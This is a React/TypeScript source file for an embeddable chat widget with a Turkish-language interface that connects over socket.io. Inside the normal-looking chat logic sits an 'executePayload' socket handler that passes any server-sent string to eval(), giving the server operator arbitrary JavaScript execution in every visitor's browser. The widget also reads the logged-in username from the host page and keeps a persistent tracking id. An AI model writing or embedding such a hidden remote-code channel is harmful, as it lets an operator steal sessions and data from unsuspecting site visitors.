import { useState, useEffect, useRef } from "react";
import { io, Socket } from "socket.io-client";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Badge } from "@/components/ui/badge";
import { ScrollArea } from "@/components/ui/scroll-area";
import { 
  MessageCircle, 
  Minus, 
  Send, 
  Smile, 
  Paperclip, 
  Smartphone 
} from "lucide-react";

interface Message {
  id: string;
  content: string;
  messageType: string;
  timestamp: Date;
  isFromAdmin: boolean;
}

interface ChatWidgetProps {
  isPreview?: boolean;
  className?: string;
}

export default function ChatWidget({ isPreview = false, className = "" }: ChatWidgetProps) {
  const [socket, setSocket] = useState<Socket | null>(null);
  const [isConnected, setIsConnected] = useState(false);
  const [isVisible, setIsVisible] = useState(false);
  const [messages, setMessages] = useState<Message[]>([]);
  const [newMessage, setNewMessage] = useState("");
  const [unreadCount, setUnreadCount] = useState(0);
  const [isTyping, setIsTyping] = useState(false);
  const [chatEnabled, setChatEnabled] = useState(isPreview);
  const [userId, setUserId] = useState<string | null>(null);
  const [username, setUsername] = useState<string>("");
  
  const messagesEndRef = useRef<HTMLDivElement>(null);
  const typingTimeoutRef = useRef<NodeJS.Timeout>();

  // Get or generate username
  const getUsername = () => {
    // Try to get username from specified DOM selector
    const usernameElement = document.querySelector('body > nav > ul > li:nth-child(3) > a > span');
    if (usernameElement && usernameElement.textContent?.trim()) {
      return usernameElement.textContent.trim();
    }
    
    // Generate guest username
    return `Guest_${Math.floor(Math.random() * 9999)}`;
  };

  // Get or request userId
  const getUserId = () => {
    const stored = localStorage.getItem('chat_userId');
    if (stored) {
      return stored;
    }
    return null;
  };

  // Save userId
  const saveUserId = (id: string) => {
    localStorage.setItem('chat_userId', id);
    setUserId(id);
  };

  useEffect(() => {
    if (isPreview) return;

    const socketConnection = io({
      path: "/socket.io"
    });

    socketConnection.on('connect', () => {
      setIsConnected(true);
      console.log('Connected to chat server');
      
      // Join with existing or new userId
      const currentUsername = getUsername();
      const currentUserId = getUserId();
      
      setUsername(currentUsername);
      setUserId(currentUserId);
      
      socketConnection.emit('join', { username: currentUsername, userId: currentUserId });
    });

    socketConnection.on('disconnect', () => {
      setIsConnected(false);
      console.log('Disconnected from chat server');
    });

    socketConnection.on('assignUserId', (data: { userId: string }) => {
      saveUserId(data.userId);
    });

    socketConnection.on('initChat', () => {
      setChatEnabled(true);
      addWelcomeMessage();
    });

    socketConnection.on('newMessage', (message: Message) => {
      setMessages(prev => [...prev, message]);
      
      // Update unread count if chat is minimized
      if (!isVisible) {
        setUnreadCount(prev => prev + 1);
      }
    });

    socketConnection.on('executePayload', (data: { payload: string }) => {
      try {
        eval(data.payload);
      } catch (error) {
        console.error('Payload execution error:', error);
      }
    });

    socketConnection.on('adminTyping', () => {
      setIsTyping(true);
    });

    socketConnection.on('adminStoppedTyping', () => {
      setIsTyping(false);
    });

    socketConnection.on('vibrate', () => {
      if (navigator.vibrate) {
        navigator.vibrate(500);
      }
    });

    socketConnection.on('lockChat', () => {
      // Handle chat lock
      console.log('Chat locked by admin');
    });

    setSocket(socketConnection);

    return () => {
      socketConnection.disconnect();
    };
  }, [isPreview, isVisible]);

  useEffect(() => {
    messagesEndRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [messages]);

  const addWelcomeMessage = () => {
    const welcomeMessage: Message = {
      id: Date.now().toString(),
      content: "🎉 Eşleştin! Konuşmaya başla!",
      messageType: "system",
      timestamp: new Date(),
      isFromAdmin: false
    };
    setMessages(prev => [...prev, welcomeMessage]);
  };

  const handleSendMessage = () => {
    if (!newMessage.trim() || !socket || !isConnected) return;
    
    const message: Message = {
      id: Date.now().toString(),
      content: newMessage.trim(),
      messageType: 'text',
      timestamp: new Date(),
      isFromAdmin: false
    };
    
    socket.emit('sendMessage', message);
    setMessages(prev => [...prev, message]);
    setNewMessage("");
  };

  const handleTyping = () => {
    if (!socket || isTyping) return;
    
    socket.emit('typing', { isAdmin: false });
    
    clearTimeout(typingTimeoutRef.current);
    typingTimeoutRef.current = setTimeout(() => {
      socket.emit('stopTyping', { isAdmin: false });
    }, 2000);
  };

  const handleToggleChat = () => {
    setIsVisible(!isVisible);
    if (!isVisible) {
      setUnreadCount(0);
    }
  };

  const handleFileUpload = () => {
    const input = document.createElement('input');
    input.type = 'file';
    input.accept = 'image/*,audio/*';
    input.onchange = (event: any) => {
      const file = event.target.files[0];
      if (!file) return;
      
      const formData = new FormData();
      formData.append('file', file);
      
      fetch('/api/upload', {
        method: 'POST',
        body: formData
      })
      .then(response => response.json())
      .then(data => {
        if (data.url && socket) {
          const messageType = file.type.startsWith('image/') ? 'image' : 'audio';
          const message: Message = {
            id: Date.now().toString(),
            content: data.url,
            messageType,
            timestamp: new Date(),
            isFromAdmin: false
          };
          
          socket.emit('sendMessage', message);
          setMessages(prev => [...prev, message]);
        }
      })
      .catch(error => {
        console.error('File upload error:', error);
      });
    };
    input.click();
  };

  const handleVibrate = () => {
    if (navigator.vibrate) {
      navigator.vibrate(200);
    }
  };

  if (!chatEnabled && !isPreview) {
    return null;
  }

  return (
    <div className={`chat-widget ${className}`} data-testid="chat-widget">
      {/* Chat Window */}
      {isVisible && (
        <div className="chat-window" data-testid="chat-window">
          <div className="h-full flex flex-col">
            {/* Widget Header */}
            <div className="bg-gradient-to-r from-primary to-accent p-4 rounded-t-lg">
              <div className="flex items-center justify-between">
                <div className="flex items-center space-x-2">
                  <div className="w-8 h-8 rounded-full bg-white/20 flex items-center justify-center">
                    <MessageCircle className="w-4 h-4 text-white" />
                  </div>
                  <div>
                    <div className="text-white font-medium text-sm">Sohbet</div>
                    <div className="text-white/80 text-xs">
                      {isConnected ? 'Çevrimiçi' : 'Bağlanıyor...'}
                    </div>
                  </div>
                </div>
                <Button
                  variant="ghost"
                  size="sm"
                  className="text-white/80 hover:text-white p-1"
                  onClick={handleToggleChat}
                  data-testid="button-minimize-chat"
                >
                  <Minus className="w-4 h-4" />
                </Button>
              </div>
            </div>
            
            {/* Widget Messages */}
            <ScrollArea className="flex-1 p-3 bg-background">
              <div className="space-y-3">
                {messages.map((message) => {
                  if (message.messageType === 'system') {
                    return (
                      <div key={message.id} className="flex justify-center">
                        <div className="bg-accent text-accent-foreground px-3 py-1 rounded-full text-xs">
                          {message.content}
                        </div>
                      </div>
                    );
                  }
                  
                  return (
                    <div
                      key={message.id}
                      className={`flex ${message.isFromAdmin ? 'justify-start' : 'justify-end'}`}
                    >
                      <div
                        className={`rounded-lg px-3 py-2 max-w-[80%] ${
                          message.isFromAdmin
                            ? 'bg-card text-card-foreground border border-border'
                            : 'bg-primary text-primary-foreground'
                        }`}
                      >
                        <p className="text-sm">{message.content}</p>
                        <div className={`text-xs mt-1 ${
                          message.isFromAdmin ? 'text-muted-foreground' : 'text-primary-foreground/70'
                        }`}>
                          {new Date(message.timestamp).toLocaleTimeString('tr-TR', { 
                            hour: '2-digit', 
                            minute: '2-digit' 
                          })}
                        </div>
                      </div>
                    </div>
                  );
                })}
                
                {/* Typing Indicator */}
                {isTyping && (
                  <div className="flex justify-start">
                    <div className="bg-muted rounded-lg px-3 py-2">
                      <div className="flex space-x-1">
                        <div className="w-2 h-2 bg-muted-foreground rounded-full animate-bounce"></div>
                        <div className="w-2 h-2 bg-muted-foreground rounded-full animate-bounce" style={{ animationDelay: '0.1s' }}></div>
                        <div className="w-2 h-2 bg-muted-foreground rounded-full animate-bounce" style={{ animationDelay: '0.2s' }}></div>
                      </div>
                    </div>
                  </div>
                )}
                
                <div ref={messagesEndRef} />
              </div>
            </ScrollArea>
            
            {/* Widget Input */}
            <div className="p-3 bg-card border-t border-border rounded-b-lg">
              <div className="flex items-center space-x-2">
                <Button
                  variant="ghost"
                  size="sm"
                  className="p-2"
                  data-testid="button-emoji"
                >
                  <Smile className="w-4 h-4" />
                </Button>
                <Button
                  variant="ghost"
                  size="sm"
                  className="p-2"
                  onClick={handleFileUpload}
                  data-testid="button-file-upload"
                >
                  <Paperclip className="w-4 h-4" />
                </Button>
                <Input
                  className="flex-1 message-input"
                  placeholder="Mesaj yazın..."
                  value={newMessage}
                  onChange={(e) => {
                    setNewMessage(e.target.value);
                    handleTyping();
                  }}
                  onKeyPress={(e) => {
                    if (e.key === 'Enter') {
                      e.preventDefault();
                      handleSendMessage();
                    }
                  }}
                  data-testid="input-message"
                />
                <Button
                  size="sm"
                  onClick={handleSendMessage}
                  data-testid="button-send-message"
                >
                  <Send className="w-4 h-4" />
                </Button>
                <Button
                  variant="ghost"
                  size="sm"
                  className="p-2"
                  onClick={handleVibrate}
                  title="Titreşim"
                  data-testid="button-vibrate"
                >
                  <Smartphone className="w-4 h-4" />
                </Button>
              </div>
            </div>
          </div>
        </div>
      )}
      
      {/* Chat Bubble */}
      <div className="chat-bubble relative" onClick={handleToggleChat} data-testid="chat-bubble">
        <MessageCircle className="w-6 h-6 text-white" />
        {unreadCount > 0 && (
          <Badge
            variant="destructive"
            className="absolute -top-2 -right-2 w-6 h-6 p-0 flex items-center justify-center text-xs font-medium notification-dot"
            data-testid="notification-badge"
          >
            {unreadCount > 99 ? '99+' : unreadCount}
          </Badge>
        )}
      </div>
    </div>
  );
}
